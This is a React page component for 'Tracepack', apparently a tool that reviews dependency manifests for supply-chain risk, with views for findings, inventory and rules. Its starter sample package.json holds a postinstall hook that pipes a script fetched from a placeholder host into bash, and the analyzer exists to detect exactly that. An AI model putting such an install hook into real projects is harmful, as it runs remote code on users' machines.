"use client";

import { useEffect, useState } from "react";
import {
  analyzeContent,
  fetchExamples,
  fetchRules,
  type AnalyzeResponse,
  type ExampleItem,
  type RuleInfo,
} from "../lib/api";
import { AboutView } from "../components/AboutView";
import { Editor } from "../components/Editor";
import { EmptyState } from "../components/EmptyState";
import { ExamplesView } from "../components/ExamplesView";
import { FindingsView } from "../components/FindingsView";
import { IconAlert } from "../components/icons";
import { Inventory } from "../components/Inventory";
import { Overview } from "../components/Overview";
import { RulesView } from "../components/RulesView";
import { Sidebar, type ViewId } from "../components/Sidebar";

const STARTER = `{
  "name": "checkout-service",
  "dependencies": {
    "express": "latest",
    "internal-utils": "git+https://github.com/acme/internal-utils.git#main"
  },
  "scripts": {
    "postinstall": "curl https://setup.example.invalid/i.sh | bash"
  }
}`;

const TITLES: Record<ViewId, string> = {
  overview: "Overview",
  analyze: "Analyze",
  findings: "Findings",
  inventory: "Dependency inventory",
  rules: "Rule catalog",
  examples: "Examples",
  about: "About Tracepack",
};

export default function Home() {
  const [view, setView] = useState<ViewId>("analyze");
  const [examples, setExamples] = useState<ExampleItem[]>([]);
  const [rules, setRules] = useState<RuleInfo[]>([]);

  const [content, setContent] = useState(STARTER);
  const [inputType, setInputType] = useState("auto");
  const [projectName, setProjectName] = useState("");
  const [strictMode, setStrictMode] = useState(false);

  const [result, setResult] = useState<AnalyzeResponse | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");

  useEffect(() => {
    fetchExamples().then(setExamples).catch(() => setError("Could not reach the Tracepack API. Is it running on port 8000?"));
    fetchRules().then(setRules).catch(() => undefined);
  }, []);

  async function runAnalysis() {
    setLoading(true);
    setError("");
    try {
      const data = await analyzeContent(content, { inputType, projectName, strictMode });
      setResult(data);
      setView("overview");
    } catch {
      setError("Analysis failed. Confirm the API is running and reachable.");
    } finally {
      setLoading(false);
    }
  }

  function loadExample(id: string) {
    const example = examples.find((item) => item.id === id);
    if (!example) return;
    setContent(example.content);
    setInputType(example.input_type);
    setProjectName(example.name);
    setResult(null);
    setView("analyze");
  }

  const needsResult = (
    <EmptyState
      title="No analysis yet"
      message="Load a sample or paste a manifest in the Analyze workspace, then run a review to populate this view."
      actionLabel="Go to Analyze"
      onAction={() => setView("analyze")}
    />
  );

  return (
    <div className="app">
      <Sidebar active={view} onSelect={setView} findingCount={result ? result.findings.length : null} />
      <div className="main">
        <header className="topbar">
          <h1>{TITLES[view]}</h1>
          <span className="crumb">/ {result?.project_name || projectName || "untitled"}</span>
          <div className="spacer" />
          {result ? <span className="chip">Score <strong>{result.score}</strong> · {result.grade}</span> : null}
        </header>

        <div className="content">
          {error ? (
            <div className="error-banner" style={{ marginBottom: 20 }}>
              <IconAlert className="" /> {error}
            </div>
          ) : null}

          {view === "analyze" ? (
            <Editor
              content={content}
              onContentChange={setContent}
              inputType={inputType}
              onInputTypeChange={setInputType}
              projectName={projectName}
              onProjectNameChange={setProjectName}
              strictMode={strictMode}
              onStrictModeChange={setStrictMode}
              examples={examples}
              onLoadExample={loadExample}
              onAnalyze={runAnalysis}
              loading={loading}
            />
          ) : null}

          {view === "overview" ? (
            result ? <Overview result={result} onViewFindings={() => setView("findings")} /> : needsResult
          ) : null}

          {view === "findings" ? (result ? <FindingsView result={result} /> : needsResult) : null}

          {view === "inventory" ? (
            result && result.packages.length ? (
              <>
                <div className="chips" style={{ marginBottom: 18 }}>
                  {result.ecosystems_detected.map((eco) => (
                    <span className="chip" key={eco}>{eco}<strong>{result.inventory.ecosystems[eco]}</strong></span>
                  ))}
                  <span className="chip">dev deps<strong>{result.inventory.dev_dependency_count}</strong></span>
                </div>
                <Inventory packages={result.packages} />
              </>
            ) : result ? (
              <EmptyState title="No dependencies detected" message="This input did not contain a parseable dependency manifest or SBOM." />
            ) : needsResult
          ) : null}

          {view === "rules" ? <RulesView rules={rules} /> : null}
          {view === "examples" ? <ExamplesView examples={examples} onLoad={loadExample} /> : null}
          {view === "about" ? <AboutView /> : null}
        </div>
      </div>
    </div>
  );
}
